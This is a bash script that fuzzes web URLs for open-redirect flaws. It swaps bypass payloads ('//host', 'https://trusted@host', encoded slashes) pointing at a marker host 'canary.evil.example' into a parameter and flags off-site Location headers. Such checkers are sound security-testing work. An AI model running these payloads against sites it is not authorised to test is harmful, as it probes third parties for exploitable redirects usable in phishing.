#!/usr/bin/env bash
# Open-redirect Location-header checker.
#   check.sh -u "https://t/redirect?url=FUZZ"        # single URL, FUZZ = payload slot
#   check.sh -l candidates.txt                       # each line a full URL with FUZZ
#   check.sh -u "https://t/r?next=FUZZ" -p payloads.txt
# Flags each response: OFFSITE (Location points to the marker host) vs same-origin/none.
# No auth handling here — pass cookies via CURL_OPTS env if needed. Heavy lists -> run on the VPS.
set -u
MARKER_HOST="canary.evil.example"          # change to a host you control / a collaborator domain
PAYLOADS=""; URL=""; LIST=""
while [ $# -gt 0 ]; do case "$1" in
  -u) URL="$2"; shift 2;;
  -l) LIST="$2"; shift 2;;
  -p) PAYLOADS="$2"; shift 2;;
  *) echo "unknown arg: $1" >&2; exit 2;;
esac; done

# default payload set if none given: the most reliable off-site primitives
default_payloads() {
  printf '%s\n' \
    "//$MARKER_HOST" "///$MARKER_HOST" "https://$MARKER_HOST" \
    "https://trusted@$MARKER_HOST" "https://trusted\\@$MARKER_HOST" \
    "/%2f%2f$MARKER_HOST" "https:/$MARKER_HOST"
}

test_one() {
  local u="$1"
  local loc
  loc=$(curl -s -I ${CURL_OPTS:-} --max-time 15 "$u" | tr -d '\r' | grep -i '^location:' | head -1 | cut -d' ' -f2-)
  if [ -z "$loc" ]; then
    echo "[ none ] $u"
  elif printf '%s' "$loc" | grep -qiE "(^|[/@.])$MARKER_HOST"; then
    echo "[OFFSITE] $u  ->  $loc"
  else
    echo "[ same ] $u  ->  $loc"
  fi
}

feed_payloads() { [ -n "$PAYLOADS" ] && cat "$PAYLOADS" || default_payloads; }

if [ -n "$URL" ]; then
  if printf '%s' "$URL" | grep -q FUZZ; then
    while IFS= read -r p; do
      [ -z "$p" ] && continue; case "$p" in \#*) continue;; esac
      enc=$(printf '%s' "$p" | sed 's/ /%20/g')
      test_one "${URL//FUZZ/$enc}"
    done < <(feed_payloads)
  else
    test_one "$URL"
  fi
elif [ -n "$LIST" ]; then
  while IFS= read -r u; do
    [ -z "$u" ] && continue; case "$u" in \#*) continue;; esac
    if printf '%s' "$u" | grep -q FUZZ; then
      while IFS= read -r p; do
        [ -z "$p" ] && continue; case "$p" in \#*) continue;; esac
        enc=$(printf '%s' "$p" | sed 's/ /%20/g')
        test_one "${u//FUZZ/$enc}"
      done < <(feed_payloads)
    else
      test_one "$u"
    fi
  done < "$LIST"
else
  echo "usage: check.sh -u <url[/FUZZ]> [-p payloads.txt] | -l candidates.txt" >&2; exit 2
fi
